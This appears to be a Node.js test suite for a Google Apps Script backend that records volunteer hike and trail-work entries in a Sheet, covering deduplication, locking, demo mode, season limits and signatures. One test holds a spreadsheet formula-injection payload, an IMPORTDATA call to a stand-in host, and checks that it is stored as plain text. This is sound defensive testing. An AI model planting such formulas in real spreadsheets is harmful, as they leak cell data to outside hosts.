// POST a=log end to end against the fake Sheet: where an entry lands, duplicate skipping by entry_id, the lock,
// demo mode, the season, and what a=me reads back.

import assert from 'node:assert/strict';
import { test } from 'node:test';

import { challengeOn, entry, loadCodeGs, OTHER_VID, plain, sign, VID } from './harness.mjs';

/** POST a=log as `vid`, signed; with vid null the body carries no vid or sig at all, as in demo mode. */
function log(gs, fields = {}, vid = VID) {
  const who = vid === null ? {} : { vid, sig: sign(vid) };
  return gs.post({ a: 'log', ...who, entry: entry(fields) });
}

/** The fake Sheet's row as {header: value}. */
function byHeader(sheet, row) {
  return Object.fromEntries(sheet.header().map((h, i) => [h, row[i]]));
}

test('a signed entry lands in Entries, one row, shaped by header', () => {
  const gs = loadCodeGs({ now: '2027-05-02T14:30:00Z' });
  assert.deepEqual(log(gs, { note: 'Squeezed through on the second try', lat: 41.2348, lon: -74.1546 }), {
    ok: true,
    duplicate: false,
  });
  const sheet = gs.sheet('Entries');
  assert.equal(sheet.body().length, 1);
  const row = byHeader(sheet, sheet.body()[0]);
  assert.equal(row.received.toISOString(), '2027-05-02T14:30:00.000Z');
  assert.deepEqual(
    { ...row, received: undefined },
    {
      received: undefined,
      vid: VID,
      entry_id: '3f2a9c1e-7b4d-4e8a-9c0f-1a2b3c4d5e6f',
      challenge_id: 'H02',
      kind: 'hike',
      trail: 'AT',
      done_on: '2027-05-01',
      lat: 41.2348,
      lon: -74.1546,
      note: 'Squeezed through on the second try',
      hours: '',
      photo_count: 0,
      source: 'app',
    },
  );
  assert.equal(gs.sheet('Demo'), null);
});

test('the same entry_id sent twice lands once, and the second answer says duplicate', () => {
  const gs = loadCodeGs();
  assert.deepEqual(log(gs), { ok: true, duplicate: false });
  assert.deepEqual(log(gs), { ok: true, duplicate: true });
  assert.equal(gs.sheet('Entries').body().length, 1);
});

test('a second entry for the same challenge is kept as its own row', () => {
  const gs = loadCodeGs();
  log(gs);
  assert.deepEqual(log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000002' }), { ok: true, duplicate: false });
  assert.equal(gs.sheet('Entries').body().length, 2);
});

test('an entry_id of digits keeps its leading zeros, so its duplicate is still caught', () => {
  const gs = loadCodeGs();
  log(gs, { entry_id: '00012345' });
  assert.equal(gs.sheet('Entries').body()[0][2], '00012345');
  assert.deepEqual(log(gs, { entry_id: '00012345' }), { ok: true, duplicate: true });
});

test('a note starting with "=" is stored as words, never as a formula', () => {
  const gs = loadCodeGs();
  log(gs, { note: '=IMPORTDATA("https://example.invalid/?"&B2)' });
  const note = byHeader(gs.sheet('Entries'), gs.sheet('Entries').body()[0]).note;
  assert.equal(note, '=IMPORTDATA("https://example.invalid/?"&B2)');
});

test('every append to a tab happens while holding the script lock, which is released and flushed after', () => {
  const gs = loadCodeGs();
  log(gs);
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000002' });
  const appends = gs.book.log.filter((l) => l.op === 'appendRow' || l.op === 'insertSheet');
  assert.ok(appends.length >= 4, 'tabs created and rows appended');
  assert.ok(
    appends.every((l) => l.locked),
    JSON.stringify(appends),
  );
  assert.equal(gs.lock.held, false);
  assert.deepEqual(gs.lock.waits, [30000, 30000]);
  assert.equal(gs.book.flushes, 2);
});

test('when the lock stays busy for 30 s the phone is told busy and to retry, and nothing is written', () => {
  const gs = loadCodeGs();
  gs.lock.busy = true;
  assert.deepEqual(log(gs), { ok: false, error: 'busy', retry: true });
  assert.equal(gs.sheet('Entries'), null);
});

test('Volunteers gets a volunteer once, on their first entry, with the display name left blank', () => {
  const gs = loadCodeGs({ now: '2027-04-01T12:00:00Z' });
  log(gs);
  gs.setNow('2027-04-09T12:00:00Z');
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000002' });
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000003' }, OTHER_VID);
  const volunteers = gs.sheet('Volunteers');
  assert.deepEqual(volunteers.header(), ['vid', 'first seen', 'display name']);
  assert.deepEqual(
    volunteers.body().map((r) => [r[0], r[1].toISOString(), r[2]]),
    [
      [VID, '2027-04-01T12:00:00.000Z', ''],
      [OTHER_VID, '2027-04-09T12:00:00.000Z', ''],
    ],
  );
});

test('an entry without a vid is demo: it goes to Demo, not Entries, and nobody is added to Volunteers', () => {
  const gs = loadCodeGs();
  assert.deepEqual(log(gs, {}, null), { ok: true, duplicate: false });
  assert.equal(gs.sheet('Entries'), null);
  assert.equal(gs.sheet('Volunteers'), null);
  const demo = gs.sheet('Demo');
  assert.equal(demo.body().length, 1);
  assert.equal(byHeader(demo, demo.body()[0]).vid, '');
  assert.deepEqual(log(gs, {}, null), { ok: true, duplicate: true });
});

test('once Demo holds DEMO_MAX_ROWS rows a demo entry is answered ok, kept:false, and not written', () => {
  const gs = loadCodeGs();
  log(gs, {}, null);
  const demo = gs.sheet('Demo');
  const max = gs.run('DEMO_MAX_ROWS');
  for (let i = demo.body().length; i < max; i++) demo.rows.push(['', '', `filler-entry-${i}`]);
  assert.equal(demo.body().length, max);
  const unsent = { entry_id: 'bbbbbbbb-0000-4000-8000-000000000001' };
  assert.deepEqual(log(gs, unsent, null), { ok: true, duplicate: false, kept: false });
  assert.equal(demo.body().length, max);
  assert.deepEqual(
    log(gs, {}, null),
    { ok: true, duplicate: true },
    'a duplicate is still recognised past the ceiling',
  );
  assert.deepEqual(log(gs, unsent), { ok: true, duplicate: false }, 'a signed entry is not held back by a full Demo');
  assert.equal(gs.sheet('Entries').body().length, 1);
});

test('entries on the Demo tab never count in the season tally that a=me reports', () => {
  const gs = loadCodeGs();
  log(gs, {}, null);
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000002', challenge_id: 'W02' }, null);
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000003', challenge_id: 'H12' });
  assert.deepEqual(gs.get({ a: 'me' }).tally, { done: 1, hikes: 1, work: 0, photos: 0 });
});

test('a demo entry dated before the season is accepted, so the app can be tried in winter', () => {
  const gs = loadCodeGs({ now: '2027-01-15T12:00:00Z' });
  assert.deepEqual(log(gs, { done_on: '2027-01-15' }, null), { ok: true, duplicate: false });
});

test('a signed entry is accepted on both season days, March 1 and October 1, and refused a day outside', () => {
  const gs = loadCodeGs();
  let n = 0;
  const at = (done_on) => log(gs, { done_on, entry_id: `aaaaaaaa-0000-4000-8000-00000000000${n++}` });
  assert.equal(at('2027-03-01').ok, true);
  assert.equal(at('2027-10-01').ok, true);
  assert.deepEqual(at('2027-02-28'), { ok: false, error: 'outside_season', retry: false });
  assert.deepEqual(at('2027-10-02'), { ok: false, error: 'outside_season', retry: false });
  assert.equal(gs.sheet('Entries').body().length, 2);
});

test('an unknown challenge id or a date that is not a real day is refused before any tab is touched', () => {
  const gs = loadCodeGs();
  assert.deepEqual(log(gs, { challenge_id: 'H99' }), { ok: false, error: 'unknown_challenge', retry: false });
  assert.deepEqual(log(gs, { challenge_id: 'h02' }), { ok: false, error: 'unknown_challenge', retry: false });
  for (const done_on of ['2027-02-29', '2027-5-1', '05/01/2027', '', undefined, 20270501]) {
    assert.deepEqual(log(gs, { done_on }), { ok: false, error: 'bad_date', retry: false }, String(done_on));
  }
  assert.deepEqual(gs.book.log, []);
});

test('an AT-only hike logged as the Highlands Trail lands as AT, and a=me reads it back as AT', () => {
  // The case behind the rule: written as HT, it would count toward a hike on each of the three trails.
  const gs = loadCodeGs();
  const challenge_id = challengeOn('AT', 'hike');
  assert.deepEqual(log(gs, { challenge_id, trail: 'HT' }), { ok: true, duplicate: false });
  assert.equal(byHeader(gs.sheet('Entries'), gs.sheet('Entries').body()[0]).trail, 'AT');
  const mine = gs.get({ a: 'me', vid: VID, sig: sign(VID) }).entries;
  assert.deepEqual(
    mine.map((e) => [e.challenge_id, e.trail]),
    [[challenge_id, 'AT']],
  );
});

test('a Long Path hike logged with no trail lands as LP: the challenge says which', () => {
  const gs = loadCodeGs();
  assert.deepEqual(log(gs, { challenge_id: challengeOn('LP', 'hike'), trail: null }), { ok: true, duplicate: false });
  assert.equal(byHeader(gs.sheet('Entries'), gs.sheet('Entries').body()[0]).trail, 'LP');
});

test('an any-of-the-three hike logged with no trail, or "TC", is kept with an empty trail, not refused', () => {
  const gs = loadCodeGs();
  const challenge_id = challengeOn('ANY', 'hike');
  const ids = [
    'aaaaaaaa-0000-4000-8000-0000000000a1',
    'aaaaaaaa-0000-4000-8000-0000000000a2',
    'aaaaaaaa-0000-4000-8000-0000000000a3',
  ];
  [null, '', 'TC'].forEach((trail, i) => {
    assert.deepEqual(log(gs, { entry_id: ids[i], challenge_id, trail }), { ok: true, duplicate: false }, `${trail}`);
  });
  assert.deepEqual(log(gs, { challenge_id, trail: 'lp' }), { ok: true, duplicate: false });
  const rows = gs
    .sheet('Entries')
    .body()
    .map((row) => byHeader(gs.sheet('Entries'), row).trail);
  assert.deepEqual(rows, ['', '', '', 'LP']);
});

test('a body that is not JSON, or names no known action, is refused as such', () => {
  const gs = loadCodeGs();
  assert.deepEqual(gs.post('vid=1&entry=2'), { ok: false, error: 'bad_json', retry: false });
  assert.deepEqual(gs.post('[1,2]'), { ok: false, error: 'bad_json', retry: false });
  assert.deepEqual(gs.post({ a: 'delete' }), { ok: false, error: 'unknown_action', retry: false });
  assert.deepEqual(JSON.parse(gs.ctx.doPost({}).getContent()), { ok: false, error: 'bad_json', retry: false });
});

test('a signed log with a bad signature writes nothing', () => {
  const gs = loadCodeGs();
  const answer = gs.post({ a: 'log', vid: VID, sig: sign(OTHER_VID), entry: entry() });
  assert.deepEqual(answer, { ok: false, error: 'bad_signature', retry: false });
  assert.deepEqual(gs.book.log, []);
});

test("a=me returns only this volunteer's entries, and a tally of challenges done across everyone", () => {
  const gs = loadCodeGs();
  log(gs, { trail: 'lp', challenge_id: 'H12', done_on: '2027-06-02' });
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000002', challenge_id: 'W02', trail: 'TC' });
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000003', challenge_id: 'W02', trail: 'TC' }); // logged twice
  log(gs, { entry_id: 'aaaaaaaa-0000-4000-8000-000000000004', challenge_id: 'H12' }, OTHER_VID);
  const answer = gs.get({ a: 'me', vid: VID, sig: sign(VID) });
  assert.deepEqual(answer.entries, [
    { entry_id: '3f2a9c1e-7b4d-4e8a-9c0f-1a2b3c4d5e6f', challenge_id: 'H12', done_on: '2027-06-02', trail: 'LP' },
    { entry_id: 'aaaaaaaa-0000-4000-8000-000000000002', challenge_id: 'W02', done_on: '2027-05-01', trail: 'TC' },
    { entry_id: 'aaaaaaaa-0000-4000-8000-000000000003', challenge_id: 'W02', done_on: '2027-05-01', trail: 'TC' },
  ]);
  assert.deepEqual(answer.tally, { done: 3, hikes: 2, work: 1, photos: 0 });
});

test("a=me reads a done_on cell the organiser retyped as a date back as YYYY-MM-DD in the Sheet's time zone", () => {
  const gs = loadCodeGs();
  log(gs);
  const sheet = gs.sheet('Entries');
  sheet.put(1, 6, '2027-06-02'); // typed without an apostrophe: the fake, like Sheets, stores a Date
  assert.equal(Object.prototype.toString.call(sheet.rows[1][6]), '[object Date]');
  const answer = gs.get({ a: 'me', vid: VID, sig: sign(VID) });
  assert.equal(answer.entries[0].done_on, '2027-06-02');
});

test('an exception inside a request becomes server_error with retry, and the detail goes to the log', () => {
  const gs = loadCodeGs();
  gs.ctx.SpreadsheetApp.getActiveSpreadsheet = () => {
    throw new Error('Service Spreadsheets timed out');
  };
  assert.deepEqual(log(gs), { ok: false, error: 'server_error', retry: true });
  assert.match(plain(gs.logs).flat().join(' '), /timed out/);
  assert.equal(gs.lock.held, false);
});
